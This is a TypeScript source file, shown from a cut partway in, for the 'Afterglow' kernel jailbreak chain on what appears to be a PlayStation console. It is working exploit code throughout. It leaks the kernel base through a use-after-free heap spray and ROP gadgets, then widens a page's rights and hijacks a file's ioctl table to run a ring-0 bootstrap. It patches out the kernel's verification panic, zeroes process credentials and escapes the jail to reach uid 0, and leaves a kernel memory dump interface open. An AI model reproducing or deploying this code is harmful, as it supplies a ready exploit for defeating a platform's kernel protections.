  /* The chain hands the gate over here so the dump can be asked for long after the jailbreak finished: a slow dump is then never mistaken for a step. */
  let GATE_IFACE: Gate | null = null
  let GATE_KBASE: BigInt | null = null

  function gateDump (want?: number) {
    const k = GATE_IFACE
    const kbase = GATE_KBASE
    if (!k || !kbase) {
      say('[d] no live gate in this process -- run the chain first')
      return -1
    }
    return dumpText(function (src, dst, len) { return k.copy(dst, src, len, false) },
      kbase, want || 0, 'gate')
  }

  // --------------------------------------------------------------- veri

  /* The console's own deferred panic: a failed verification is remembered in BSS and fired a minute or two later, when the system goes quiet. */

  function twoBytes (b: Uint8Array | null) {
    if (!b) return 'unreadable'
    const hex = function (v: number) { return ('0' + v.toString(16)).slice(-2) }
    return hex(b[0]!) + ' ' + hex(b[1]!)
  }

  function veriPatches (k: Gate, kbase: BigInt) {
    const list = VERI[FW_KEY]
    if (!list) { say('[v] no veri patches for ' + FW_KEY + ' -- skipped'); return false }
    const to = new Uint8Array(2)
    to[0] = 0xeb // jmp $+0: the branch falls through instead of panicking
    to[1] = 0x00
    let done = 0
    for (let i = 0; i < list.length; i++) {
      const p = list[i]!
      const at = plus(kbase, p.at)
      const have = twoBytes(k.read(at, 2))
      if (have === 'eb 00') {
        say('[v] ' + p.what + ': already `jmp $+0` at ' + text(at))
        done++
        continue
      }
      if (have !== p.was) {
        say('[v] ' + p.what + ': ' + have + ' at ' + text(at) +
          ', expected ' + p.was + ' -- left alone')
        continue
      }
      if (!k.write(at, to)) { say('[v] ' + p.what + ': write refused at ' + text(at)); continue }
      const back = twoBytes(k.read(at, 2))
      if (back === 'eb 00') {
        say('[v] ' + p.what + ': ' + p.was + ' -> eb 00 at ' + text(at))
        done++
      } else {
        say('[v] ' + p.what + ': did not stick, now ' + back)
      }
    }
    say('[v] veri patched ' + done + ' of ' + list.length)
    return done === list.length
  }

  // ------------------------------------------------------------- the run

  function attempt (fw: string) {
    lines.length = 0
    FW_KEY = fw
    LAST_SHOT = null
    LAST_ALLOWED = []
    K = KERNEL[fw] || null
    const bootHex = BOOTSTRAP[fw] || null
    say('afterglow on ' + fw + ', host vue-after-free')
    toast('Using Afterglow ' + fw)

    if (!K) { return finish('[0] no kernel table for ' + fw) }
    if (!bootHex) { return finish('[0] no bootstrap for ' + fw) }

    try {
      const missing = seedStubs()
      if (missing.length) return finish('[0] no libkernel stub for ' + missing.join(','))

      const pin = pinCore()
      if (!pin.ok) {
        return finish('[0] cpu pin failed (' + pin.note + '). Unpinned, the free and the refill' +
          ' land in different per cpu buckets and the pivot takes a stranger\'s stack.')
      }
      LAST_ALLOWED = pin.cores
      say('[0] pinned to core ' + pin.core + ' of [' + pin.allowed + ']')

      /* Is the kernel already open? A reload would otherwise burn triggers against a kernel that has been done once already. */
      const m0 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0)
      if (i32(m0) !== -1 && i32(sc(S.mprotect, q(m0.lo, m0.hi), 0x4000, 7)) === 0) {
        KERNEL_OPEN = true
        /* Not a failure and not a reason to reboot: another chain got here first in this boot, so there is nothing to add. */
        say('[0] this kernel is already open -- another chain got here first this boot')
        save_to('/data/afterglow_fail.txt',
          '[afterglow] kernel already open on ' + FW_KEY + '\n' + lines.join('\n') + '\n')
        return false
      }

      const lib = findLib('libSceLibcInternal.sprx')
      let libc = lib.base
      let via = lib.at ? 'dynlib ' + lib.at : ''
      if (!libc && libc_addr && (libc_addr.lo & 0x3fff) === 0) {
        libc = libc_addr
        via = 'userland libc_addr (' + lib.note + ')'
      }
      if (!libc) return finish('[0] ' + (lib.note || 'libc is not mapped'))
      say('[0] libc ' + text(libc) + ' via ' + via)

      const gad: Record<string, BigInt> = {}
      for (const name in GADGETS) {
        const want = unhex(GADGETS[name]![1])
        const at = plus(libc, GADGETS[name]![0])
        if (!sameBytes(rdbuf(at, want.length), want)) {
          return finish('[0] gadget ' + name + ' is missing -- not the libc build we know')
        }
        gad[name] = at
      }
      say('[0] all ' + Object.keys(GADGETS).length + ' gadgets verified')

      const shot = shooter(gad)
      LAST_SHOT = shot
      const hostPage = plus(libc, HOST.page)
      const hostFree = plus(libc, HOST.free)

      // ---- [1] the kernel base --------------------------------------------

      let kbase = STATE.base
      if (kbase) {
        say('[1] base ' + text(kbase) + ', carried over from this boot')
      } else {
        const win = alloc(TUNE.window + 16)
        wipe(win, TUNE.window + 16)

        const r = shot.take(function (c) {
          /* round down to the slab start, so the window also covers the neighbours below the freed object */
          c.gad('rcx')
          c.num(14)
          c.gad('shr')
          c.gad('shl')
          c.grab(win.at, TUNE.window)
        })

        const at = function (off: number) { return qAt(win, off) }

        /* four kernel pointers spaced 0x20/0x40/0x50 apart name the object */
        let found: BigInt | null = null
        for (let off = 0; off <= TUNE.window - 0x20; off += 8) {
          const a = at(off)
          if (a.hi !== 0xffffffff) continue
          const b = at(off + 8); const c2 = at(off + 0x10); const d = at(off + 0x18)
          if (b.hi === 0xffffffff && c2.hi === 0xffffffff && d.hi === 0xffffffff &&
            ((b.lo - a.lo) >>> 0) === 0x20 &&
            ((c2.lo - a.lo) >>> 0) === 0x40 &&
            ((d.lo - a.lo) >>> 0) === 0x50) { found = a; break }
        }

        /* A second reading: the base sits on a 16 KiB grid, so the anchor can only show up at one offset within a page. */
        let voted: BigInt | null = null
        const mark = K.anchor % 0x4000
        const tally: Record<number, number> = {}
        for (let off = 0; off <= TUNE.window - 8; off += 8) {
          const a = at(off)
          if (a.hi !== 0xffffffff || a.lo === 0xffffffff) continue
          if (a.lo % 0x4000 !== mark) continue
          const b = (a.lo - K.anchor) >>> 0
          if (b % 0x4000 !== 0) continue
          tally[b] = (tally[b] || 0) + 1
        }
        let best: number | null = null
        let top = 0; let second = 0
        for (const b in tally) {
          const n = tally[b]!
          if (n > top) { second = top; best = Number(b); top = n } else if (n > second) second = n
        }
        if (best !== null && top > second) voted = q(best + K.anchor, 0xffffffff)

        if (found && voted && !same(found, voted)) {
          return finish('[1] the two readings disagree: ' + text(found) + ' against ' + text(voted))
        }
        const pick = found || voted
        if (pick && ((pick.lo - K.anchor) >>> 0) % 0x4000 !== 0) {
          return finish('[1] ' + text(pick) + ' is not on the 16 KiB grid')
        }

        say('[1] leak: queue=' + r + ' sprays=' + shot.sprayed + ' anchor=' +
          (pick ? text(pick) : 'missed') +
          ((pick && voted && same(pick, voted)) ? ' (both readings agree)' : ''))
        if (!pick) {
          if (r === null && shot.sprayed === 0) {
            return finish('    no free apm unit left -- this boot is spent, close the app')
          }
          return finish('    the spray did not take')
        }
        kbase = plus(pick, -K.anchor)
        STATE.base = kbase
        say('    base ' + text(kbase))
      }

      const kat = function (rva: number) { return plus(kbase, rva) }

      // ---- [2] the probe descriptor ---------------------------------------

      let probe = -1
      let node = ''
      for (let i = 0; i < PROBE_NODES.length && probe < 0; i++) {
        probe = i32(sc(S.open, cstr(PROBE_NODES[i]!).at, 0))
        if (probe >= 0) node = PROBE_NODES[i]!
      }
      if (probe < 0) return finish('[2] no device node opened for the probe descriptor')

      for (let off = 0; off <= HOST.last - HOST.free - 4; off += 4) {
        if (rd4(plus(hostFree, off)) !== 0) {
          return finish('[2] the spare room behind libc is occupied -- nothing written')
        }
      }
      say('[2] probe fd ' + probe + ' on ' + node + ', ' + (HOST.last - HOST.free) + ' bytes of spare room')

      // ---- [3] thread -> process -> file -> ops ----------------------------

      const note = alloc(128)
      const ftab = alloc(0x100)
      wipe(note, 128)
      wipe(ftab, 0x100)

      const r2 = shot.take(function (c) {
        c.slot(kat(K!.swap_rbp))
        c.save_rax(note.at)
        c.slot(kat(K!.swap_rbp))
        c.load_rax(note.at)
        c.follow(0)
        c.follow(-0x148) // thread
        c.save_rax(plus(note.at, 8))
        c.gad('load8') // process
        c.save_rax(plus(note.at, 16))
        c.follow(0x48) // descriptor table
        c.follow(0) // open file array
        c.follow(probe * 8) // our file
        c.save_rax(plus(note.at, 40))
        c.gad('load8') // its operation table
        c.save_rax(plus(note.at, 48))
        c.grab(ftab.at, 0x58)
      }, 0x1000)

      const file = qAt(note, 40)
      const ops = qAt(note, 48)
      say('[3] chain=' + (r2 === null ? ('null -- ' + shot.why) : r2) + ' file=' + text(file) + ' ops=' + text(ops))
      if (!inHeap(file) || !inText(ops)) return finish('    handles implausible -- nothing written')

      let sane = 0
      for (let k = 0; k < 10; k++) if (inText(qAt(ftab, k * 8))) sane++
      if (sane < 6) return finish('    operation table unusable, ' + sane + ' of 10')

      // ---- [4] the mapping that covers the host page ----------------------

      const reach = TUNE.entries
      const maps = alloc(reach * TUNE.stride + 0x100)
      wipe(maps, reach * TUNE.stride)

      const walkLoop = function (c: Chain) {
        for (let k = 0; k < reach; k++) {
          const src = c.grab(plus(maps.at, k * TUNE.stride), TUNE.stride)
          c.load_rax(c.where(src))
          c.gad('load8')
        }
      }

      const r2b = shot.take(function (c) {
        c.slot(kat(K!.swap_rbp))
        c.save_rax(note.at)
        c.slot(kat(K!.swap_rbp))
        c.load_rax(note.at)
        c.follow(0)
        c.follow(-0x148) // thread
        c.gad('load8') // process
        c.follow(0x168) // address space
        c.gad('load8') // first mapping
        walkLoop(c)
      }, 0x1000 + reach * 0x100)
      say('[3b] address space walked, chain=' +
        (r2b === null ? ('null -- ' + shot.why) : r2b))
      if (!ran(r2b)) {
        return finish('    the chain did not run -- the hole was refilled with a real object')
      }

      let hit: number | null = null
      let walked = 0
      for (let k = 0; k < reach; k++) {
        const from = qAt(maps, k * TUNE.stride + 0x20)
        const upto = qAt(maps, k * TUNE.stride + 0x28)
        if (from.lo === 0 && from.hi === 0 && upto.lo === 0 && upto.hi === 0) break
        /* the list is circular and its head spans the whole address space, so it matches everything; anything wider than a terabyte is that head */
        if (upto.hi - from.hi > 0x100) break
        walked = k + 1
        const above = from.hi < hostPage.hi || (from.hi === hostPage.hi && from.lo <= hostPage.lo)
        const below = hostPage.hi < upto.hi || (hostPage.hi === upto.hi && hostPage.lo < upto.lo)
        if (above && below) { hit = k; break }
      }
      if (hit === null) return finish('[4] no mapping covers the host page, ' + walked + ' walked')
      /* the address of entry k is the forward pointer of entry k-1, so the first entry has nothing to take it from */
      if (hit === 0) return finish('[4] the host page is the first mapping -- cannot address it')

      const rights = rd4(plus(maps.at, hit * TUNE.stride + 0x5c))
      const locked = rd4(plus(maps.at, hit * TUNE.stride + 0x88))
      const here = qAt(maps, (hit - 1) * TUNE.stride + 0x08)
      const now = rights % 256
      const ceiling = Math.floor(rights / 256) % 256

      say('[4] mapping ' + hit + ' at ' + text(here) + ' rights=0x' + now.toString(16) +
        ' ceiling=0x' + ceiling.toString(16))
      if (locked % 2 === 1 || !inHeap(here) || now === 0 || ceiling === 0 ||
        Math.floor(now / 4) % 2 !== 1) {
        return finish('    not the mapping we want -- nothing written')
      }

      // ---- [5] widen it and take over the file ----------------------------

      /* the page already reads and executes; all it lacks is write. */
      let widened = rights
      if (Math.floor(widened / 0x200) % 2 === 0) widened += 0x200

      const wRights = alloc(16)
      wr4(wRights.at, widened)
      const wTable = alloc(16)
      pokeAt(wTable, 0, ftab.at)
      pokeAt(ftab, 0x18, hostFree) // the ioctl slot

      const r3 = shot.take(function (c) {
        c.put(plus(here, 0x5c), wRights.at, 4)
        c.put(plus(file, 0x08), wTable.at, 8)
      })
      say('[5] widen and hook: ' + (r3 === null ? ('null -- ' + shot.why) : r3))
      if (!ran(r3)) return finish('    chain did not run -- kernel untouched')

      if (i32(sc(S.mprotect, hostPage, 0x1000, 7)) !== 0) {
        return finish('    page did not turn writable -- not calling into it')
      }
      const boot = unhex(bootHex)
      wrbuf(hostFree, boot)
      if (!sameBytes(rdbuf(hostFree, boot.length), boot)) {
        return finish('    bootstrap did not stick')
      }

      const m1 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0)
      const before = i32(sc(S.mprotect, q(m1.lo, m1.hi), 0x4000, 7))
      sc(S.ioctl, probe, 0xC0000000 + (8 * 0x10000) + (97 * 0x100) + 1, alloc(64).at)
      const m2 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0)
      const after = i32(sc(S.mprotect, q(m2.lo, m2.hi), 0x4000, 7))

      /* The file has to go back before anything closes it, or fo_close walks into the forged table. */
      const k = openRing0(hostFree)
      const thread = (before !== 0 && after === 0) ? k.thread() : null
      const gated = thread !== null && inHeap(thread)

      if (!(gated && k.write_v(plus(file, 0x08), ops))) {
        const wOld = alloc(16)
        pokeAt(wOld, 0, ops)
        shot.take(function (c) { c.put(plus(file, 0x08), wOld.at, 8) })
      }
      sc(S.close, probe)

      if (before === 0 || after !== 0) {
        return finish('[6] kernel unchanged, rwx ' + before + ' before and ' + after + ' after -- ' +
          shot.fired + ' shots used')
      }
      say('[6] kernel patched, rwx is open -- ' + shot.fired + ' shots used')

      // ---- [7] everything from here runs through the gate -----------------

      if (!gated) return finish('[7] the gate did not answer')
      const base2 = k.base()
      if (!base2 || !same(base2, kbase)) {
        return finish('[7] the gate reports ' + (base2 ? text(base2) : 'nothing') +
          ', the leak said ' + text(kbase))
      }
      say('[7] gate is live, thread ' + text(thread))

      // ---- [v] the deferred panic -----------------------------------------
      /* First thing through the gate, before anything else writes to kernel text: the check that fires a minute after boot has to be off already. */
      const veri_ok = veriPatches(k, kbase)
      if (!veri_ok) say('[v] continuing -- the console may panic once it goes quiet')

      // ---- [8] credentials ------------------------------------------------

      const proc = k.read_v(plus(thread as BigInt, 0x08))
      const fdt = proc && k.read_v(plus(proc, 0x48))
      const ofs = fdt && k.read_v(fdt)
      if (!ofs || !inHeap(ofs)) return finish('[8] descriptor table unreadable')

      const ucred = proc && k.read_v(plus(proc, 0x40))
      if (!ucred || !inHeap(ucred)) return finish('[8] no credentials')

      const z4 = new Uint8Array([0, 0, 0, 0])
      const credOffs = [0x04, 0x08, 0x0c, 0x14]
      for (let i = 0; i < credOffs.length; i++) k.write(plus(ucred, credOffs[i]!), z4)
      k.write(plus(ucred, 0x10), new Uint8Array([1, 0, 0, 0])) // cr_ngroups

      const prison0 = k.read_v(kat(K.prison0))
      if (!prison0 || !inText(prison0)) {
        return finish('[8] prison0 pointer is ' + text(prison0) + ' -- not touching credentials')
      }
      k.write_v(plus(ucred, 0x30), prison0) // cr_prison

      const caps = new Uint8Array(16)
      for (let i = 0; i < 16; i++) caps[i] = 0xff
      k.write(plus(ucred, 0x60), caps)

      const rootvnode = k.read_v(kat(K.rootvnode))
      if (!rootvnode || !inHeap(rootvnode)) return finish('[8] rootvnode is not set')
      k.write_v(plus(fdt, 0x10), rootvnode) // fd_rdir
      k.write_v(plus(fdt, 0x18), rootvnode) // fd_jdir

      if (i32(sc(S.getuid)) !== 0) return finish('[8] still not root')
      say('[8] jailbroken, uid 0')

      // ---- [9] hand the kernel interface over -----------------------------

      const iface = {
        base: kbase,
        dump: gateDump,
        defused: false
      }

      jsmaf.afterglow = iface
      say('[9] kernel interface is live -- ' + shot.devs.length + ' handles held open')

      /* With autoclose the app closes itself, and closing it is exactly the exit that walks these handles. */
      const defused = teardown(k, kbase, ofs, shot.devs, shot.queues, hostFree)
      iface.defused = defused
      say(defused
        ? 'handles defused -- this app may close'
        : 'handles are NOT defused -- cold boot instead')

      /* The dump is not a step of the chain any more: the gate is left open so it can be asked for from the menu, or by any script, at any point in this boot. */
      GATE_IFACE = k
      GATE_KBASE = kbase

      save_report(defused)
      // Root is not a toast: GoldHEN's own notification is the success. A
      // teardown that did not take is the one thing worth interrupting for.
      if (!defused) toast('Afterglow: the handles are NOT defused -- cold boot instead')
      return true
    } catch (e) {
      return finish('[!] threw: ' + (e as Error).message)
    }
  }

  /* What a leak that did not take leaves behind, and how much of it userland can undo by itself. */
  function abandon () {
    let cores = false
    if (LAST_ALLOWED.length) {
      const mask = alloc(16)
      wipe(mask, 16)
      for (let i = 0; i < LAST_ALLOWED.length; i++) {
        const c = LAST_ALLOWED[i]!
        mask.u8[c >> 3]! = mask.u8[c >> 3]! | (1 << (c & 7))
      }
      try { cores = i32(sc(S.cpuset_setaffinity, 3, 1, -1, 16, mask.at)) === 0 } catch (e) { cores = false }
    }

    say('[x] core mask ' + (cores ? 'restored' : 'left as it was') +
      ' -- the notes stay, closing the app is the short path again')
  }

  function finish (why: string) {
    say(why)
    /* This process cannot run the chain again -- loader.js refuses a second start, and after the free the apm units the leak spent are gone. */
    jsmaf.chain_failed = why.replace(/^ +/, '')
    /* Whether anything was spent on the leak. */
    jsmaf.chain_failed_spent = !!LAST_SHOT && (LAST_SHOT.fired > 0 || LAST_SHOT.sprayed > 0)
    /* The notification first: it is the one thing a person in front of the TV needs, and every step below it touches memory a failed free may have moved. */
    toast('Afterglow failed: ' + why.replace(/^ +/, ''))

    /* Anything that got as far as the free left the exit path in the state the block above describes: undo what userland can before saying so. */
    /* Only the core mask is left to put back, and pinning changed it whether or not the free fired -- so any shot is worth the one syscall. */
    if (LAST_SHOT) {
      log('[afterglow] undoing what userland can: ' + LAST_SHOT.fired + ' fired, ' +
        LAST_SHOT.sprayed + ' sprayed')
      abandon()
    } else {
      log('[afterglow] the chain never armed a shot -- nothing to undo')
    }
    /* A failed chain leaves nothing behind for a person to read: the app log is a few lines on the TV, and the serial console never sees it. */
    save_to('/data/afterglow_fail.txt',
      '[afterglow] failed on ' + FW_KEY + '\n' + lines.join('\n') + '\n')
    log('[afterglow] failure recorded -- handing back to the loader')
    return false
  }

  function save_report (defused: boolean) {
    save_to('/data/afterglow_root.txt',
      '[afterglow] root on ' + FW_KEY + '\n' + lines.join('\n') +
      '\ndefused=' + (defused ? 'yes' : 'no') + '\n')
    save_to(BOOT_STAMP, String(boot_seconds()) + '\n')
  }

  /* Whether the chain can run on this firmware at all: the bootstrap carries its own kernel addresses, so a KERNEL row without a BOOTSTRAP row is not enough. */
  function supported (fw: string) {
    return !!(KERNEL[fw] && BOOTSTRAP[fw])
  }

  function kernelOpen () {
    return KERNEL_OPEN
  }

  /* The same first probe attempt() makes -- an anonymous page made RWX, which only a kernel that is already patched allows -- but on its own: no stubs seeded, no core pinned, nothing allocated beyond the mapped page. */
  function kernelOpenProbe () {
    if (KERNEL_OPEN) return true

    let m: BigInt
    try {
      m = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0)
    } catch (e) {
      return false
    }
    if (i32(m) === -1) return false

    try {
      if (i32(sc(S.mprotect, q(m.lo, m.hi), 0x4000, 7)) === 0) {
        KERNEL_OPEN = true
        return true
      }
    } catch (e) {
      return false
    }

    return false
  }

  return { attempt, dump: gateDump, dumpWith: dumpText, supported, kernelOpen, kernelOpenProbe }
})()

/* Pre-flight: has something already opened this kernel in this boot? Answered with the chain's own first probe, so no chain has to start to find out. */
export function afterglow_kernel_open_probe () {
  try {
    return afterglow.kernelOpenProbe()
  } catch (e) {
    log('[afterglow] kernel-open probe threw: ' + (e as Error).message)
    return false
  }
}

/* The chain stopped because the kernel was already open (nothing was spent on the leak yet). */
export function afterglow_kernel_open () {
  try {
    return afterglow.kernelOpen()
  } catch (e) {
    return false
  }
}

export function afterglow_supports (fw: string) {
  try {
    return afterglow.supported(fw)
  } catch (e) {
    return false
  }
}

export function afterglow_jailbreak (fw: string) {
  try {
    return afterglow.attempt(fw)
  } catch (e) {
    log('[afterglow] threw: ' + (e as Error).message)
    return false
  }
}

/* The same file, read through whatever this process has: the loader passes the older kernel interface here when the boot has no gate. */
export function afterglow_dump_read (readInto: (src: BigInt, dst: BigInt, len: number) => boolean,
  base: BigInt, bytes?: number, source?: string) {
  try {
    return afterglow.dumpWith(readInto, base, bytes || 0, source || 'external')
  } catch (e) {
    log('[afterglow] dump threw: ' + (e as Error).message)
    return -1
  }
}
